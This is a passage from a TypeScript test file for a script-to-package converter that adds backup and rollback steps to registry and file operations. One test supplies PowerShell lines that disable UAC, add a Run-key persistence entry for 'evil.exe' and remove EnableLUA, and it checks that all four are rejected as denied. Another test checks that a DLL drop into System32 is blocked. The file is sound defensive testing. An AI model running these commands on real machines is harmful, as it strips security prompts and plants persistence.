    expect(res.valid).toBe(true);
    const pkg = res.package!;

    const preFlight = pkg.execution.pre_flight ?? [];
    expect(preFlight.map((s) => s.op)).toContain(
      "READ_REGISTRY 'HKCU\\Software\\Example\\One\\Alpha' → $prev_reg_1",
    );
    expect(preFlight.map((s) => s.op)).toContain(
      "READ_REGISTRY 'HKCU\\Software\\Example\\Two\\Beta' → $prev_reg_2",
    );
    expect(
      preFlight.find((s) => s.op.includes("$prev_reg_1"))?.on_fail,
    ).toBe("CONTINUE");

    const rbOps = pkg.rollback.steps.map((s) => s.op);
    expect(rbOps).toEqual([
      "IF $prev_reg_2",
      "SET_REGISTRY 'HKCU\\Software\\Example\\Two' 'Beta' '$prev_reg_2'",
      "END_IF",
      "IF $prev_reg_1",
      "SET_REGISTRY 'HKCU\\Software\\Example\\One' 'Alpha' '$prev_reg_1'",
      "END_IF",
    ]);
    expect(validatePackage(pkg).valid).toBe(true);
  });

  it("fails closed at conversion time on denied registry keys including EnableLUA and ConsentPromptBehaviorAdmin", () => {
    const res = convertScriptToJfx(
      [
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name 'EnableLUA' -Value '0'",
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name 'ConsentPromptBehaviorAdmin' -Value '0'",
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'Persist' -Value 'evil.exe'",
        "Remove-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name 'EnableLUA'",
      ].join("\n"),
      { language: "powershell", platform: "windows" },
    );
    expect(res.valid).toBe(false);
    expect(res.package).toBeNull();
    expect(res.unsupportedLines).toHaveLength(4);
    expect(res.unsupportedLines.every((u) => u.reason.toLowerCase().includes("denied"))).toBe(true);
  });

  it("allows standalone idempotent sfc and dism scan/repair conversions to pass VAL-02", () => {
    for (const cmd of [
      "sfc /scannow",
      "sfc /verifyonly",
      "dism /Online /Cleanup-Image /CheckHealth",
      "dism /Online /Cleanup-Image /ScanHealth",
      "dism /Online /Cleanup-Image /RestoreHealth",
    ]) {
      const res = convertScriptToJfx(cmd, {
        language: "powershell",
        platform: "windows",
      });
      expect(res.valid, `expected standalone '${cmd}' conversion to pass`).toBe(true);
      expect(res.package).not.toBeNull();
      expect(validatePackage(res.package!).valid).toBe(true);
    }
  });

  it("emits conditional BACKUP_FILE pre-flight and RESTORE_FILE/DELETE_FILE rollback for cp and Copy-Item", () => {
    const bashCp = convertScriptToJfx(
      "cp /tmp/source-a.conf /tmp/dest-a.conf\ncp /tmp/source-b.conf /tmp/dest-b.conf",
      { language: "bash", platform: "linux" },
    );
    expect(bashCp.valid).toBe(true);
    const bashPkg = bashCp.package!;
    expect(bashPkg.execution.steps.map((s) => s.op)).toEqual([
      "COPY_FILE '/tmp/source-a.conf' '/tmp/dest-a.conf'",
      "COPY_FILE '/tmp/source-b.conf' '/tmp/dest-b.conf'",
    ]);
    const bashPre = (bashPkg.execution.pre_flight ?? []).map((s) => s.op);
    expect(bashPre).toContain("IF CHECK_FILE exists '/tmp/dest-a.conf'");
    expect(bashPre).toContain("BACKUP_FILE '/tmp/dest-a.conf'");
    expect(bashPre).toContain("BACKUP_FILE '/tmp/dest-b.conf'");
    expect(bashPre.filter((op) => op === "END_IF")).toHaveLength(2);

    const bashRb = bashPkg.rollback.steps.map((s) => s.op);
    expect(bashRb).toContain("RESTORE_FILE '/tmp/dest-a.conf'");
    expect(bashRb).toContain("DELETE_FILE '/tmp/dest-a.conf'");
    expect(bashRb).toContain("RESTORE_FILE '/tmp/dest-b.conf'");
    expect(bashRb).toContain("DELETE_FILE '/tmp/dest-b.conf'");
    expect(bashRb.filter((op) => op === "END_IF")).toHaveLength(4);
    expect(validatePackage(bashPkg).valid).toBe(true);

    const psCopy = convertScriptToJfx(
      "Copy-Item -Path 'C:\\Temp\\src.txt' -Destination 'C:\\Temp\\dst.txt' -Force",
      { language: "powershell", platform: "windows" },
    );
    expect(psCopy.valid).toBe(true);
    const psPkg = psCopy.package!;
    expect(psPkg.execution.steps.map((s) => s.op)).toEqual([
      "COPY_FILE 'C:\\Temp\\src.txt' 'C:\\Temp\\dst.txt'",
    ]);
    expect(psPkg.execution.pre_flight?.map((s) => s.op)).toContain("BACKUP_FILE 'C:\\Temp\\dst.txt'");
    expect(psPkg.rollback.steps.map((s) => s.op)).toContain("RESTORE_FILE 'C:\\Temp\\dst.txt'");
    expect(psPkg.rollback.steps.map((s) => s.op)).toContain("DELETE_FILE 'C:\\Temp\\dst.txt'");
    expect(validatePackage(psPkg).valid).toBe(true);

    const blockedCopy = convertScriptToJfx(
      "Copy-Item -Recurse 'C:\\Temp\\a' 'C:\\Temp\\b'\nCopy-Item 'C:\\Temp\\a.txt' 'C:\\Windows\\System32\\evil.dll'",
      { language: "powershell", platform: "windows" },
    );
    expect(blockedCopy.valid).toBe(false);
    expect(blockedCopy.unsupportedLines).toHaveLength(2);
  });
});
